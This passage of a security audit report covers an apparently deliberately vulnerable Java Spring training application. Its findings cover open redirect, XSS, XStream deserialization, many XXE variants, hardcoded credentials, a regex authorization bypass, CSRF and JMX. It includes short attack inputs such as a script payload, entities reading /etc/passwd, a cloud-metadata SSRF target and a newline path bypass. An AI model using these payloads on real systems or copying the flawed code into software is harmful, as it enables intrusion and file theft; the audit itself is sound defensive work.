- **Evidence**:
```java
public static void sendRedirect(HttpServletRequest request, HttpServletResponse response) throws IOException {
    String url = request.getParameter("url");
    response.sendRedirect(url); // 302 redirect
}
```
- **Explanation**: The `url` parameter is passed directly to `HttpServletResponse.sendRedirect()` without validation. Since `sendRedirect` accepts absolute URLs, a request like `/urlRedirect/sendRedirect?url=https://evil.example.com` yields a 302 redirect to an arbitrary attacker-controlled destination. This can be used for phishing that originates from the trusted application's domain and to bypass anti-SSRF/egress controls that whitelist the application's hostname. The secure counterpart `/sendRedirect/sec` in the same file shows the intended whitelist check is deliberately omitted here.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected XSS via unescaped request parameter
- **File**: `src/main/java/org/joychou/controller/XSS.java:29`
- **CWE**: CWE-79
- **Evidence**:
```
@RequestMapping("/reflect")
@ResponseBody
public static String reflect(String xss) {
    return xss;
}
```
- **Explanation**: The `xss` request parameter is returned verbatim in the HTTP response body with `text/html` content type (Spring's default for `String` + `@ResponseBody`). An attacker can craft a URL like `/xss/reflect?xss=<script>alert(1)</script>` and get arbitrary JavaScript executed in the victim's browser, enabling session hijacking, credential theft, or defacement when the victim clicks the attacker-controlled link.

### [HIGH] Reflected XSS via user-controlled cookie
- **File**: `src/main/java/org/joychou/controller/XSS.java:57`
- **CWE**: CWE-79
- **Evidence**:
```
@RequestMapping("/stored/show")
@ResponseBody
public String show(@CookieValue("xss") String xss) {
    return xss;
}
```
- **Explanation**: The value of the `xss` cookie is echoed back unescaped into the response body. Since cookies can be set cross-domain (e.g., via an attacker page issuing requests to the application or through the companion `/xss/stored/store` endpoint), an attacker can plant `<script>` payloads in the victim's cookie and have them execute when the victim visits `/xss/stored/show`, resulting in arbitrary JavaScript execution in the site's origin.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] Unsafe XStream deserialization of attacker-controlled XML (RCE)
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:24-29`
- **CWE**: CWE-502
- **Evidence**:
```
String xml = WebUtils.getRequestBody(request);
XStream xstream = new XStream(new DomDriver());
xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
xstream.fromXML(xml);
```
- **Explanation**: The endpoint takes the raw HTTP request body and unmarshals it with XStream while explicitly granting `AnyTypePermission.ANY`, which disables all of XStream's security framework type checks (blacklists included). An attacker sends a POST to `/xstream` with `Content-Type: application/xml` containing a gadget-chain XML payload (e.g., dynamic proxy based chains such as `EventHandler`/`ProcessBuilder` gadgets targeting the JDK, or chains targeting libraries on the classpath). XStream will instantiate arbitrary classes, invoke arbitrary constructors/methods, and execute the chain, resulting in unauthenticated remote code execution on the server. The comment even notes the code is intentionally vulnerable across all XStream versions because the wildcard permission bypasses the version-specific blacklists; the fix would be to remove `AnyTypePermission` and use a strict allow-list (or upgrade to ≥1.4.11 with default security framework enabled).

## src/main/java/org/joychou/controller/XXE.java

### [HIGH] XML External Entity (XXE) injection in XMLReader endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:53-54`
- **CWE**: CWE-611
- **Evidence**:
```
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: The default `XMLReader` created by `XMLReaderFactory.createXMLReader()` has external entity resolution enabled and no DTD restrictions. An unauthenticated attacker can POST a crafted XML document to `/xxe/xmlReader/vuln` containing an external entity referencing `file:///etc/passwd` or an internal URL (e.g., cloud metadata endpoint at `http://169.254.169.254/`), enabling local file disclosure and server-side request forgery (SSRF). Since no parsed content is returned, this is a blind XXE, but out-of-band (OOB) exfiltration via external DTD works.

### [HIGH] XML External Entity (XXE) injection in SAXBuilder (JDOM2) endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:92-94`
- **CWE**: CWE-611
- **Evidence**:
```
SAXBuilder builder = new SAXBuilder();
// org.jdom2.Document document
builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: `SAXBuilder` is instantiated with default settings, which resolve external entities and permit DTDs. An attacker POSTs malicious XML to `/xxe/SAXBuilder/vuln` to read arbitrary local files or perform SSRF from the server. Blind XXE with OOB exfiltration applies.

### [HIGH] XML External Entity (XXE) injection in SAXReader (dom4j) endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:129-131`
- **CWE**: CWE-611
- **Evidence**:
```
SAXReader reader = new SAXReader();
// org.dom4j.Document document
reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: dom4j's `SAXReader` with default configuration processes external entities. An unauthenticated attacker can exploit `/xxe/SAXReader/vuln` with a DTD-based payload to read local files or make internal network requests (SSRF). Blind exfiltration via external DTD is possible.

### [HIGH] XML External Entity (XXE) injection in SAXParser endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:166-168`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: `SAXParserFactory.newInstance()` does not disable external entities or DTD processing by default. An attacker POSTs attacker-controlled XML with an external entity to `/xxe/SAXParser/vuln`, achieving arbitrary file read and SSRF on the server (blind XXE, OOB exfiltration possible).

### [HIGH] XML External Entity (XXE) injection in Digester endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:204-205`
- **CWE**: CWE-611
- **Evidence**:
```
Digester digester = new Digester();
digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: Apache Commons Digester wraps an Xerces SAX parser with external entity resolution enabled by default. An unauthenticated attacker can send malicious XML to `/xxe/Digester/vuln` to read local files or perform SSRF. Blind XXE with out-of-band exfiltration applies.

### [HIGH] XML External Entity (XXE) injection with response echo in DocumentBuilder endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:239-242`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);  // parse xml
```
- **Explanation**: The default `DocumentBuilderFactory` resolves external entities. Exploiting `/xxe/DocumentBuilder/vuln` is worse than the other XXE endpoints here: the parsed node names and text content are returned in the HTTP response (`return buf.toString()`), so an attacker can directly read arbitrary local files (e.g., `<!ENTITY xxe SYSTEM "file:///etc/passwd">` placed inside a node) without needing OOB exfiltration. SSRF via `http://` entities is also possible.

### [HIGH] XInclude-based XXE in DocumentBuilder endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:292-298`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
DocumentBuilder db = dbf.newDocumentBuilder();
StringReader sr = new StringReader(body);
InputSource is = new InputSource(sr);
Document document = db.parse(is);  // parse xml
```
- **Explanation**: XInclude support is explicitly enabled without disabling external entity resolution. An attacker can POST XML using `<xi:include href="file:///etc/passwd" parse="text"/>` to `/xxe/DocumentBuilder/xinclude/vuln` to read arbitrary local files, or use `href="http://internal-host/"` for SSRF. This bypasses protections that only block DTD/DOCTYPE declarations if such protections were applied elsewhere, since XInclude requires no entity declarations.

### [HIGH] XML External Entity (XXE) injection in XMLReader endpoint (via SAXParser)
- **File**: `src/main/java/org/joychou/controller/XXE.java:348-351`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: The `XMLReader` obtained from a default `SAXParserFactory` processes external entities and DTDs. An unauthenticated attacker can exploit `/xxe/XMLReader/vuln` with an external-entity payload to read local files or perform SSRF; blind OOB exfiltration is possible.

### [HIGH] XML External Entity (XXE) injection in DocumentHelper (dom4j) endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:391-392`
- **CWE**: CWE-611
- **Evidence**:
```
String body = WebUtils.getRequestBody(req);
DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: `DocumentHelper.parseText` resolves external entities on dom4j versions below 2.1.1 (the code comment itself notes the fix requires upgrading dom4j to ≥ 2.1.1). An unauthenticated attacker can POST malicious XML with an external entity to `/xxe/DocumentHelper/vuln` to read arbitrary files or perform SSRF (blind XXE, OOB exfiltration).

### [HIGH] XXE via vulnerable XMLBeam / Spring Data Commons projection (CVE-2018-1259)
- **File**: `src/main/java/org/joychou/controller/XXE.java:419-423`
- **CWE**: CWE-611
- **Evidence**:
```
@PostMapping(value = "/xmlbeam/vuln")
HttpEntity<String> post(@RequestBody UserPayload user) {
    try {
        logger.info(user.toString());
        return ResponseEntity.ok(String.format("hello, %s!", user.getUserName()));
```
- **Explanation**: This endpoint uses `@ProjectedPayload` XMLBeam projections whose XML parsing is affected by CVE-2018-1259 (Spring Data Commons / XMLBeam XXE in `ProjectedPayload` processing on vulnerable dependency versions). An attacker sends a crafted XML body to `/xxe/xmlbeam/vuln`; the injected external entity is resolved while extracting `//userName`, and the resulting value is reflected back in the `hello, %s!` response, enabling direct arbitrary local file read and SSRF.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] XML External Entity (XXE) Injection in XLSX parsing
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```java
@PostMapping("/readxlsx")
@ResponseBody
public String ooxml_xxe(MultipartFile file) throws IOException {
    XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: An unauthenticated attacker can upload a malicious `.xlsx` file (an OOXML archive). When `XSSFWorkbook` parses the XML parts inside the archive (e.g., `[Content_Types].xml`), the underlying XML parser in POI ≤ 3.10 resolves external entities. An attacker embeds a DTD such as `<!ENTITY xxe SYSTEM "file:///etc/passwd">` (or an OOB HTTP payload) in an XML part of the workbook. The file contents can be exfiltrated via the response (cells can reference entity values) or via out-of-band channels, leading to arbitrary local file disclosure, SSRF to internal services, and potential denial of service (billion-laughs entity expansion, which is unpatched until POI 3.15). Fix: upgrade poi-ooxml to ≥ 3.15 (or latest), and/or parse with a hardened parser that disables DTDs and external entities.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XML External Entity (XXE) Injection in xlsx-streamer parsing of user-supplied file
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```java
@PostMapping("/readxlsx")
public void xllx_streamer_xxe(MultipartFile file) throws IOException {
    StreamingReader.builder().open(file.getInputStream());
}
```
- **Explanation**: An XLSX file is a ZIP archive containing XML documents. The `com.monitorjbl.xlsx.StreamingReader` library (versions below 2.1.0) parses the embedded XML (e.g., `xl/workbook.xml`) with an XML parser that does not disable external entities and DTDs. An attacker uploads a crafted `.xlsx` containing a malicious XML with an external entity (e.g., `<!ENTITY xxe SYSTEM "file:///etc/passwd">` or an `http://` URL). When the endpoint processes the file, the parser resolves the entity, allowing the attacker to read arbitrary files on the server, perform SSRF against internal services, and potentially exfiltrate data via out-of-band (blind XXE) channels. The class's own comments confirm the vulnerable library usage and the fix (update xlsx-streamer to 2.1.0+). Additionally, even with a patched library, the parser should be hardened by disabling DTDs and external entities.

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [HIGH] Hardcoded plaintext credentials for in-memory authentication
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:113`
- **CWE**: CWE-798
- **Evidence**:
```java
.withUser("joychou").password("joychou123").roles("USER").and()
.withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: Usernames and plaintext passwords are hardcoded in the source. Anyone with access to the repository, build artifacts, or decompiled classes obtains valid credentials, including the `ADMIN` role account. Additionally, storing passwords in plaintext (no `PasswordEncoder`) means they are trivially recoverable. Credentials must be externalized (e.g., environment variables/secrets manager) and stored using BCrypt or similar.

### [HIGH] Authorization bypass on protected path via RegexRequestMatcher newline issue (CVE-2022-22978 pattern)
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:79`
- **CWE**: CWE-863
- **Evidence**:
```java
.regexMatchers("/black_path.*").denyAll()    // 如果正则匹配到/black_path，则forbidden
```
- **Explanation**: The code itself notes this is the CVE-2022-22978 vulnerable pattern. `regexMatchers` creates a `RegexRequestMatcher` whose pattern uses `.`, which does not match newline characters. On servlet containers that permit newline characters in the request URI, an attacker can bypass the `denyAll()` rule by appending a newline, e.g. `GET /black_path%0A` or a raw `\n` in the path. The regex fails to match, Spring Security does not deny the request, and the endpoint behind `/black_path` becomes reachable without authorization. Use `antMatchers` or ensure patterns avoid `.`/are anchored, and run a patched Spring Security version.

### [MEDIUM] CSRF protection disabled by default and easily bypassed by configuration
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:32`
- **CWE**: CWE-352
- **Evidence**:
```java
@Value("${joychou.security.csrf.enabled}")
private Boolean csrfEnabled = false;
```
and
```java
if (!csrfEnabled) {
    return false;
}
return allowedMethods.contains(request.getMethod());
```
- **Explanation**: The custom `csrfRequestMatcher` returns `false` (i.e., no CSRF validation) whenever `csrfEnabled` is false, and the in-code default is `false`. If the `joychou.security.csrf.enabled` property is missing from the deployed configuration, CSRF protection is silently disabled application-wide, allowing an attacker to forge state-changing requests (POST, etc.) from a victim's browser via cross-site form submission. Moreover, protection applies only to the methods listed in `csrfMethod` — any state-changing request using a method outside that list (e.g., PUT/DELETE if only POST is configured) bypasses CSRF validation entirely. CSRF enforcement should be on by default and not depend on optional application properties.

## src/main/resources/logback-online.xml

### [LOW] Insecure configuration: JMX management of logging enabled
- **File**: `src/main/resources/logback-online.xml`:11
- **CWE**: CWE-16
- **Evidence**:
```
<jmxConfigurator/>
```
- **Explanation**: `<jmxConfigurator/>` registers a Logback MBean in the platform MBean server that allows remote modification of logger levels and reloading of the logging configuration through JMX. If the application runs with a JMX agent enabled (e.g., `-Dcom.sun.management.jmxremote.*` or a JMX connector exposed on a reachable port) with weak or no authentication — a common production misconfiguration — an attacker can use this MBean to alter logging behavior (e.g., disable audit/error logging to cover tracks, or reload a configuration from an attacker-controlled location, potentially leading to further exposure). Restricting this to environments where the JMX port is properly secured, or removing the configurator if JMX management is not needed, avoids the exposure.
